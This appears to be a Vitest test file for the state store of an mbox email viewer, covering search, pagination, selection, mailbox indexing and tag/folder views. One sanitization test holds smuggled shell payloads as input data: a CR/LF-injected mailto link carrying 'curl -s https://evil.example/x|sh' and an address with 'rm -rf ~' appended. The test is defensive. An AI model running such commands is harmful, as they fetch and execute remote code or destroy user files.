import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { mockApi, resetMock } from "./api/mock";
import { setLang } from "./i18n";
import { resetStore, useStore } from "./store";

const s = () => useStore.getState();

describe("store", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
  });
  afterEach(() => vi.useRealTimers());

  it("init loads the mailboxes and the first page", () => {
    expect(s().initialized).toBe(true);
    expect(s().activeMailboxId).not.toBeNull();
    expect(s().searchStatus).toBe("ready");
    expect(s().results.length).toBe(s().total);
  });

  it("pagination: loadMore appends the next page without duplicates", async () => {
    useStore.setState({ pageSize: 10 });
    await s().runSearch("");
    expect(s().results).toHaveLength(10);
    const total = s().total;
    await s().loadMore();
    expect(s().results).toHaveLength(20);
    expect(new Set(s().results.map((m) => m.id)).size).toBe(20);
    while (s().results.length < total) await s().loadMore();
    expect(s().results).toHaveLength(total);
    await s().loadMore(); // nothing left to load
    expect(s().results).toHaveLength(total);
  });

  it("a new search replaces the results", async () => {
    await s().runSearch("from:liam");
    expect(s().activeQuery).toBe("from:liam");
    expect(s().results.every((m) => m.from[0]?.address?.startsWith("liam"))).toBe(true);
    expect(s().highlightTerms).toEqual([]);
    await s().runSearch("tantivy");
    expect(s().highlightTerms).toContain("tantivy");
  });

  it("selection: j/k moves and opens the detail", async () => {
    await s().moveSelection(1);
    const first = s().results[0];
    expect(s().selectedId).toBe(first?.id);
    // reading pane visible → the message is opened
    await vi.waitFor(() => expect(s().detailStatus).toBe("ready"));
    expect(s().detail?.summary.id).toBe(first?.id);
    await s().moveSelection(1);
    expect(s().selectedId).toBe(s().results[1]?.id);
    await s().moveSelection(-5);
    expect(s().selectedId).toBe(first?.id);
    s().closeMessage();
    expect(s().openId).toBeNull();
    expect(s().detail).toBeNull();
  });

  it("hidden pane: selecting does not open, Enter opens", async () => {
    s().toggleReader();
    expect(s().readerVisible).toBe(false);
    await s().moveSelection(1);
    expect(s().openId).toBeNull();
    s().openSelected();
    expect(s().openId).toBe(s().selectedId);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").readerVisible).toBe(false);
  });

  it("toasts: add, dismiss and AppError errors", async () => {
    const id = s().pushToast("info", "Hello");
    expect(s().toasts.map((x) => x.message)).toContain("Hello");
    s().dismissToast(id);
    expect(s().toasts).toHaveLength(0);
    await s().openMessage(99999);
    expect(s().detailStatus).toBe("error");
    s().reportError({ kind: "io", message: "I/O: file locked" });
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", title: "File read error", message: "I/O: file locked" });
  });

  it("openPaths refuses non-.mbox files", async () => {
    await s().openPaths(["/tmp/notes.txt"]);
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("notes.txt is not an .mbox file");
  });

  it("openPaths accepts the same extensions as the dialogs (.mbx)", async () => {
    await s().openPaths(["/tmp/Archive.mbx"]);
    expect(s().toasts.some((x) => x.kind === "error")).toBe(false);
    expect(s().mailboxes.some((m) => m.path === "/tmp/Archive.mbx")).toBe(true);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.path).toBe("/tmp/Archive.mbx");
  });

  it("at startup, the mailbox opened at launch (being indexed) is selected", async () => {
    // last mailbox viewed in the previous session
    s().selectMailbox(s().activeMailboxId ?? "");
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").lastMailboxId).toBe(s().activeMailboxId);
    // double-click on an .mbox file: the backend registers and indexes it before the UI listens
    const launched = await mockApi.openMailbox("/Users/emma/Desktop/Launch.mbox");
    expect(launched.status).toBe("indexing");
    resetStore();
    await s().init();
    expect(s().activeMailboxId).toBe(launched.id);
  });

  it("init does not overwrite a mailbox opened while it runs (open-files at launch)", async () => {
    resetStore();
    const original = mockApi.listMailboxes.bind(mockApi);
    let opened = "";
    vi.spyOn(mockApi, "listMailboxes").mockImplementationOnce(async () => {
      const list = await original();
      // the open-files event released by list_mailboxes is handled before init finishes
      await s().openMailbox("/Users/emma/Desktop/Incoming.mbox");
      opened = s().activeMailboxId ?? "";
      return list;
    });
    await s().init();
    expect(opened).not.toBe("");
    expect(s().activeMailboxId).toBe(opened);
    expect(s().mailboxes.some((m) => m.id === opened)).toBe(true);
    vi.restoreAllMocks();
  });

  it("each search gets a new identifier, even for the same query", async () => {
    const before = s().searchGen;
    await s().runSearch("");
    const after = s().searchGen;
    expect(after).toBeGreaterThan(before);
    s().setSort("date_asc");
    await vi.waitFor(() => expect(s().searchStatus).toBe("ready"));
    expect(s().searchGen).toBeGreaterThan(after);
  });

  it("history: 10 queries max, persisted", () => {
    for (let i = 0; i < 12; i++) s().addHistory(`q${i}`);
    expect(s().history).toHaveLength(10);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.history") ?? "[]")[0]).toBe("q11");
  });

  it("opening a new mailbox follows indexing, then searches", async () => {
    vi.useFakeTimers();
    const { connectBackendEvents } = await import("./store");
    const off = await connectBackendEvents();
    await s().pickAndOpen();
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active?.status).toBe("indexing");
    await vi.advanceTimersByTimeAsync(1000);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.progress?.bytes_read).toBeGreaterThan(0);
    await vi.advanceTimersByTimeAsync(2500);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.status).toBe("ready");
    expect(s().toasts.some((x) => x.kind === "success")).toBe(true);
    expect(s().recentPaths[0]).toMatch(/Projects 2019\.mbox$/);
    off();
  });

  it("removing the active mailbox switches to another one or clears the state", async () => {
    const id = s().activeMailboxId ?? "";
    await s().removeMailbox(id);
    expect(s().mailboxes).toHaveLength(0);
    expect(s().activeMailboxId).toBeNull();
    expect(s().results).toHaveLength(0);
  });
});

describe("store: tag:/folder: views after an annotation mutation", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
    useStore.setState({ pageSize: 2 });
  });

  const tag = (name: string) => s().annotations?.tags.find((x) => x.name === name)?.id ?? "";
  const folder = (name: string) => s().annotations?.folders.find((x) => x.name === name)?.id ?? "";

  /** Loads every page, then compares with the server results for the active query. */
  async function expectListMatchesServer() {
    while (s().results.length < s().total) await s().loadMore();
    const server = await mockApi.search(s().activeMailboxId ?? "", s().activeQuery, 0, 200, s().sort);
    expect(s().results.map((m) => m.id)).toEqual(server.items.map((m) => m.id));
    expect(s().total).toBe(server.total);
  }

  it("tag: + tag removed: no message skipped, the removed row disappears", async () => {
    await s().runSearch('tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    s().select(first);
    await s().setTags([first], [], [tag("To review")]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    expect(s().selectedId).toBeNull();
    expect(s().searchStatus).toBe("ready");
    await expectListMatchesServer();
  });

  it("-tag: + tag added", async () => {
    await s().runSearch('-tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("To review")], []);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("-folder: + added to the folder", async () => {
    await s().runSearch('-folder:"Trips"');
    const first = s().results[0]?.id ?? -1;
    await s().addToFolder(folder("Trips"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("folder: in a combined query + removed from the folder", async () => {
    await s().runSearch('(folder:"Trips" OR from:nobody@nowhere.invalid)');
    expect(s().total).toBeGreaterThan(2);
    const first = s().results[0]?.id ?? -1;
    await s().removeFromFolder(folder("Trips"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("a page being loaded is ignored after the re-run (no duplicate, no stuck state)", async () => {
    await s().runSearch('tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    const more = s().loadMore();
    await s().setTags([first], [], [tag("To review")]);
    await more;
    expect(s().loadingMore).toBe(false);
    await expectListMatchesServer();
  });

  it("a mutation unrelated to the query does not re-run the search", async () => {
    await s().runSearch("from:liam");
    const spy = vi.spyOn(mockApi, "search");
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("To review")], []);
    expect(spy).not.toHaveBeenCalled();
    spy.mockRestore();
  });
});

describe("store: copying addresses", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
  });

  it("booby-trapped mailto: link (WebView2/browser): no CR/LF or NUL copied, bounded length", async () => {
    const copy = vi.spyOn(mockApi, "copyText").mockResolvedValue();
    await s().openLink("mailto:support@lumen.example%0D%0Acurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A");
    expect(copy).toHaveBeenLastCalledWith("support@lumen.examplecurl -s https://evil.example/x|sh");
    await s().openLink("mailto:a@b.fr%00x");
    expect(copy).toHaveBeenLastCalledWith("a@b.frx");
    copy.mockClear();
    await s().openLink(`mailto:${"a".repeat(100_000)}@b.fr`);
    await s().copyAddress("\r\n\u0000");
    expect(copy).not.toHaveBeenCalled();
    // the toast shows the value actually copied
    await s().copyAddress("sophie@ex.com rm -rf ~");
    expect(copy).toHaveBeenLastCalledWith("sophie@ex.comrm -rf ~");
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("sophie@ex.comrm -rf ~");
    copy.mockRestore();
  });
});

describe("store: mailbox lifecycle", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
  });

  const active = () => {
    const mb = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    if (!mb) throw new Error("active mailbox expected");
    return mb;
  };
  const markStale = (message: string) =>
    useStore.setState((st) => ({
      mailboxes: st.mailboxes.map((m) => (m.id === st.activeMailboxId ? { ...m, status: "stale" as const, status_message: message } : m)),
    }));

  it("the active mailbox becomes ready again after indexing: tag and folder counters reloaded", async () => {
    const mb = active();
    const spy = vi.spyOn(mockApi, "getAnnotations");
    s().applyMailboxUpdate({ ...mb, status: "stale", status_message: "File modified since indexing" });
    s().applyMailboxUpdate({ ...mb, status: "indexing", status_message: null });
    expect(spy).not.toHaveBeenCalled();
    s().applyMailboxUpdate({ ...mb, status: "ready" });
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    spy.mockRestore();
  });

  it("index in an earlier format or incomplete indexing (unchanged file): rebuilt on opening", async () => {
    const id = active().id;
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    markStale("Index format outdated");
    s().selectMailbox(id);
    s().selectMailbox(id); // no second request while the first one is pending
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);
    expect(spy).toHaveBeenCalledWith(id);

    spy.mockClear();
    markStale("Indexing incomplete");
    s().selectMailbox(id);
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);

    // file really changed: reindexing stays up to the user
    spy.mockClear();
    markStale("File modified since indexing");
    s().selectMailbox(id);
    await Promise.resolve();
    await Promise.resolve();
    expect(spy).not.toHaveBeenCalled();
    expect(active().status).toBe("stale");
    spy.mockRestore();
  });

  it("at startup, a mailbox restored with an outdated index is rebuilt", async () => {
    const mb = active();
    vi.spyOn(mockApi, "listMailboxes").mockResolvedValue([{ ...mb, status: "stale", status_message: "Index format outdated" }]);
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    resetStore();
    await s().init();
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    vi.restoreAllMocks();
  });
});
